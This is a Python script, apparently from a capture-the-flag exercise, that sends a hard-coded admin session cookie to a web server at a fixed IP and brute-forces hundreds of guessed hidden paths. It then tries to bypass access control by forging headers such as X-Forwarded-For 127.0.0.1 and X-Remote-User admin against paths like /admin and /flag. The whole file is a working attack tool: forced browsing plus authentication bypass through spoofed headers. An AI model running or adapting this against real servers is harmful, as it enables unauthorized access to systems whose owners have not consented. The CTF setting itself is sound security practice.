import time,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
def get(path, hdrs=None):
    h={"Cookie":"ct_session="+ADMIN}
    if hdrs: h.update(hdrs)
    req=urllib.request.Request(B+path, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
thematic=["the-boardroom","the-board-room","the-war-room","the-warroom","the-situation-room","the-control-room","the-command-center","the-ops-room","the-backoffice","the-back-office","the-admin-room","the-decision-room","the-decisions-room","the-executive-room","the-council-room","the-hq","the-vault","the-chamber","the-sanctum","the-floor","the-bridge","the-tank","the-table","the-pit","the-huddle-room","the-bunker","the-command-post","the-storm","eye-of-the-storm","storm-center","storm-room","high-command","highcommand","joint-chiefs","general-staff","high-table","top-table","head-table","final-table","table","huddle-room","huddle","standup-room","standup","all-hands","town-hall","townhall","woodshed","locker-room","bullpen","overseers","secretariat","chancery","governors","board-of-trustees","board-of-governors","executive-board","exec-board","chiefs-of-staff","deciders","decision-makers","decision-maker","decider"]
phrases=["where-the-real-decisions-happen","where-real-decisions-happen","where-the-decisions-happen","where-decisions-happen","the-room-where-decisions-happen","the-room-where-the-decisions-happen","room-where-decisions-happen","room-where-the-decisions-happen","room-where-it-happens","where-it-happens-room","the-room-where-it-happens","where-it-happens","the-real-decisions","real-decisions-room","real-decision-room","the-real-decision-room","the-decisions-room","decisions-room","decision-room-where-it-happens","the-decision-room","the-real-room","the-real-room-where-decisions-happen","real-decisions-happen","decisions-happen-room","decisions-happen","the-room-of-real-decisions","room-of-real-decisions"]
boards=["board","board/room","board/decisions","board/session","board/me","board/flag","board/panel","board/console","hall","chairman","chair","ceo","president","directors","board-members","boardmember","executive","management","leadership","boardroom","api/board","api/v1/board","api/boardroom","api/boardroom/decisions","api/boardroom/session"]
combo_extra=["room-where-it-happens","where-it-happens-room","theroomwhereithappens","room-where-the-real-decisions-happen","ivory-tower","penthouse","executive-suite","suite","throne-room","crown-room","classified","restricted","top-secret","topsecret","members-only","members","trustees-room","stewards-room","owners-box","owners-suite","principals-office","partners-room","founders-room","command-bunker","war-cabinet","cabinet-room","executive-briefing","briefing-center","situation-center","decision-center","decision-hall","decision-suite","board-suite","governance","oversight","authority","mandate","directive","directives","policy","policies","strategy","agenda","minutes","verdict","ruling","decree","order-room","orders","ring","circle","inner-circle","elite","privileged","chosen","select","citadel","keep","tower","control-center","operations-center","ops-center","soc-center"]
new=["cockpit","the-cockpit","flight-deck","flightdeck","pilot-house","pilothouse","wheelhouse","wheel-house","helm","the-helm","conn","the-conn","conning-tower","conningtower","chart-room","chartroom","wardroom","ward-room","ready-room","readyroom","ops-bridge","scif","the-scif","scif-room","roosevelt-room","the-oval-office","west-wing","the-west-wing","cobra","cobra-room","briefing-room-a","clean-room","cleanroom","head-office","headoffice","front-office","frontoffice","the-office","main-office","corporate-hq","war-theater","operations-theater","the-theater","the-theatre","theatre","theater","the-front-office","the-head-office","decision-table","the-decision-table","safehouse","safe-house","the-safehouse","lockdown-room","lockdownroom","panic-room","panicroom","the-panic-room","safe-room","saferoom","the-safe-room","war-table","the-war-table","map-room","the-map-room","plotting-room"]
paths=[]
for n in thematic+phrases+combo_extra+new: paths.append("/"+n)
for b in boards: paths.append("/"+b.lstrip("/"))
for n in combo_extra: paths.append("/api/"+n)
seen=set(); out=[]
for p in paths:
    if p not in seen: seen.add(p); out.append(p)
print("total edge paths",len(out),flush=True)
for p in out:
    st,b=get(p)
    if st!=404 and b"404 Not Found" not in b and st!=-1:
        print("EDGE HIT",st,p,len(b),b[:200],flush=True)
    time.sleep(0.42)
print("== trust headers fresh ==",flush=True)
ipheads=[("X-Forwarded-For","127.0.0.1"),("X-Real-IP","127.0.0.1"),("Forwarded","for=127.0.0.1"),("Client-IP","127.0.0.1"),("True-Client-IP","127.0.0.1"),("X-Forwarded-For","127.0.0.1, 10.0.0.1")]
for hn,hv in ipheads:
    for p in ["/admin","/backoffice","/room","/decisions","/flag","/internal"]:
        st,b=get(p,{hn:hv})
        if st!=404 and b"404 Not Found" not in b and st!=-1:
            print("IPHDR HIT",hn,hv,p,st,len(b),b[:200],flush=True)
        time.sleep(0.42)
for hn in ["X-Forwarded-User","X-Remote-User","X-Authenticated-User","X-Auth-Request-Email","X-Auth-Request-Groups","X-Forwarded-Email","X-Forwarded-Roles","X-User","X-Role"]:
    for p in ["/admin","/backoffice","/room","/decisions","/flag"]:
        st,b=get(p,{hn:"admin"})
        if st!=404 and b"404 Not Found" not in b and st!=-1:
            print("UHDR HIT",hn,p,st,len(b),b[:200],flush=True)
        time.sleep(0.42)
print("DONE")
